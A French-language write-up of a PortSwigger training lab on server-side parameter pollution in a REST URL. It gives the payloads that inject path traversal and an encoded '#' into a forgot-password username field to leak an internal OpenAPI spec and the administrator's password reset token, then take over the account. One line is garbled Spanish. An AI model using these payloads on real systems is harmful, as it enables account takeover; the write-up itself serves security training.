---
icon: plug
---

# Pollution de paramètres dans une URL REST côté serveur

### Exploiting server-side parameter pollution in a REST URL

{% embed url="https://portswigger.net/web-security/api-testing/server-side-parameter-pollution/lab-exploiting-server-side-parameter-pollution-in-rest-url" %}

**Objectif du laboratoire**\
Se connecter en tant qu’**administrator** et supprimer l’utilisateur **carlos**.

#### 1. Fonctionnalité « Mot de passe oublié »

On accède à la fonctionnalité _Forgot password_ et on saisit le nom d’utilisateur **administrator**.

<figure><img src="../../.gitbook/assets/{0C78BA96-E240-42AF-98CE-BFF2077D7019}.png" alt=""><figcaption></figcaption></figure>

La requête envoyée côté serveur est la suivante :

```bash
POST /forgot-password

csrf=CiKtg4vkiqLtNS3lAtIhUaMNSuOfnjh1&username=administrator
```

Réponse obtenue :

```json
{
    "result":"*****@normal-user.net",
    "type":"email"
}
```

<figure><img src="../../.gitbook/assets/{78A18812-9E8E-4CC4-AE1C-E2169B73FFAC}.png" alt=""><figcaption></figcaption></figure>

#### 2. Analyse du code JavaScript côté client

Le code JavaScript montre que la valeur `username` est envoyée telle quelle dans la requête, sans validation serveur supplémentaire.

```javascript
let forgotPwdReady = (callback) => {
    if (document.readyState !== "loading") callback();
    else document.addEventListener("DOMContentLoaded", callback);
}

function urlencodeFormData(fd){
    let s = '';
    function encode(s){ return encodeURIComponent(s).replace(/%20/g,'+'); }
    for(let pair of fd.entries()){
        if(typeof pair[1]=='string'){
            s += (s?'&':'') + encode(pair[0])+'='+encode(pair[1]);
        }
    }
    return s;
}

const validateInputsAndCreateMsg = () => {
    try {
        const forgotPasswordError = document.getElementById("forgot-password-error");
        forgotPasswordError.textContent = "";
        const forgotPasswordForm = document.getElementById("forgot-password-form");
        const usernameInput = document.getElementsByName("username").item(0);
        if (usernameInput && !usernameInput.checkValidity()) {
            usernameInput.reportValidity();
            return;
        }
        const formData = new FormData(forgotPasswordForm);
        const config = {
            method: "POST",
            headers: {
                "Content-Type": "x-www-form-urlencoded",
            },
            body: urlencodeFormData(formData)
        };
        fetch(window.location.pathname, config)
            .then(response => response.json())
            .then(jsonResponse => {
                if (!jsonResponse.hasOwnProperty("result"))
                {
                    forgotPasswordError.textContent = "Invalid username";
                }
                else
                {
                    forgotPasswordError.textContent = `Please check your email: "${jsonResponse.result}"`;
                    forgotPasswordForm.className = "";
                    forgotPasswordForm.style.display = "none";
                }
            })
            .catch(err => {
                forgotPasswordError.textContent = "Invalid username";
            });
    } catch (error) {
        console.error("Unexpected Error:", error);
    }
}

const displayMsg = (e) => {
    e.preventDefault();
    validateInputsAndCreateMsg(e);
};

forgotPwdReady(() => {
    const queryString = window.location.search;
    const urlParams = new URLSearchParams(queryString);
    const resetToken = urlParams.get('reset-token');
    if (resetToken)
    {
        window.location.href = `/forgot-password?passwordResetToken=${resetToken}`;
    }
    else
    {
        const forgotPasswordBtn = document.getElementById("forgot-password-btn");
        forgotPasswordBtn.addEventListener("click", displayMsg);
    }
});
```

Cela suggère que la valeur peut être interprétée comme faisant partie du chemin de l’API backend.

#### 3. Tentatives de pollution du paramètre `username`

* Ajout d’un `#` en fin de paramètre :

```bash
&username=administrator#
```

Réponse :

```json
{
  "type": "error",
  "result": "Invalid route. Please refer to the API definition"
}
```

* Tentative de traversée de chemins :

```bash
&username=../../../../administrator
```

Réponse : erreur _Not Found_ provenant du serveur API.

{% code overflow="wrap" %}
```json
{
  "error": "Unexpected response from API server:\n<html>\n<head>\n    <meta charset=\"UTF-8\">\n    <title>Not Found<\/title>\n<\/head>\n<body>\n    <h1>Not found<\/h1>\n    <p>The URL that you requested was not found.<\/p>\n<\/body>\n<\/html>\n"
}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{F382259F-3EE6-4C0D-B68A-346D4872FF50}.png" alt=""><figcaption></figcaption></figure>

#### 4. Découverte de la documentation OpenAPI

{% embed url="https://gist.githubusercontent.com/rodnt/250dd33af97d228cc94cd11504abef06/raw/fff03a47c9315644ee20dcedf34f4a1988fdb529/paths.txt" %}

En combinant la traversée de répertoires et le caractère `#` :

{% code overflow="wrap" %}
```bash
csrf=CiKtg4vkiqLtNS3lAtIhUaMNSuOfnjh1&username=../../../../administrator%23
```
{% endcode %}

me deucle openapi.jsojn con mucho length

<figure><img src="../../.gitbook/assets/{B2BA4C55-BA6E-47B8-BFE7-1DE9A39BFF09}.png" alt=""><figcaption></figcaption></figure>

* Message d'erreur:

```json
{
  "error": "Unexpected response from API server:\n{\n  \"openapi\": \"3.0.0\",\n  \"info\": {\n    \"title\": \"User API\",\n    \"version\": \"2.0.0\"\n  },\n  \"paths\": {\n    \"/api/internal/v1/users/{username}/field/{field}\": {\n      \"get\": {\n        \"tags\": [\n          \"users\"\n        ],\n        \"summary\": \"Find user by username\",\n        \"description\": \"API Version 1\",\n        \"parameters\": [\n          {\n            \"name\": \"username\",\n            \"in\": \"path\",\n            \"description\": \"Username\",\n            \"required\": true,\n            \"schema\": {\n        ..."
}
```

<figure><img src="../../.gitbook/assets/{AD8A2F03-18CC-4907-BC34-E6CD684F847E}.png" alt=""><figcaption></figcaption></figure>

Le serveur renvoie une erreur contenant la documentation **OpenAPI**, révélant les routes internes disponibles, notamment :

```bash
/api/internal/v1/users/administrator/field/{field}
```

#### 5. Exploitation de l’API interne

On adapte le paramètre `username` pour cibler directement l’API :

```bash
administrator/field/test%23
```

```json
{
  "type": "error",
  "result": "This version of API only supports the email field for security reasons"
}
```

<figure><img src="../../.gitbook/assets/{C6857E93-D0F9-45F6-A0E9-FC328AA41C03}.png" alt=""><figcaption></figcaption></figure>

Réponse valide avec l’email de l’administrateur.

```bash
&username=administrator/field/email%23
```

<figure><img src="../../.gitbook/assets/{82179552-D1A4-4ECF-9DAB-3B452D213B91}.png" alt=""><figcaption></figcaption></figure>

#### 6. Récupération du token de réinitialisation

```bash
../../v1/users/administrator
```

<figure><img src="../../.gitbook/assets/{3F19E1E1-9AD0-4B73-860F-C0175B591C43}.png" alt=""><figcaption></figcaption></figure>

En testant d’autres champs exposés par l’API :

<figure><img src="../../.gitbook/assets/{B1D6DF4D-805A-48C5-89A3-085CC1C9D450}.png" alt=""><figcaption></figcaption></figure>

```bash
&username=../../v1/users/administrator/field/passwordResetToken%23
```

Réponse :

```json
{
  "type": "passwordResetToken",
  "result": "guw2qorqvfcpqohuv92wb460x4da485o"
}
```

<figure><img src="../../.gitbook/assets/{CB976023-096D-4FFB-ABB7-4F67547EB0EA}.png" alt=""><figcaption></figcaption></figure>

#### 7. Réinitialisation du mot de passe administrateur

On utilise le token récupéré pour accéder à la page de réinitialisation :

```bash
/forgot-password?passwordResetToken=guw2qorqvfcpqohuv92wb460x4da485o
```

Cela permet de définir un nouveau mot de passe pour **administrator**, puis de se connecter et supprimer l’utilisateur **carlos**.

<figure><img src="../../.gitbook/assets/{62FC6673-1BF3-48BD-97E4-83470BC3F504}.png" alt=""><figcaption></figcaption></figure>
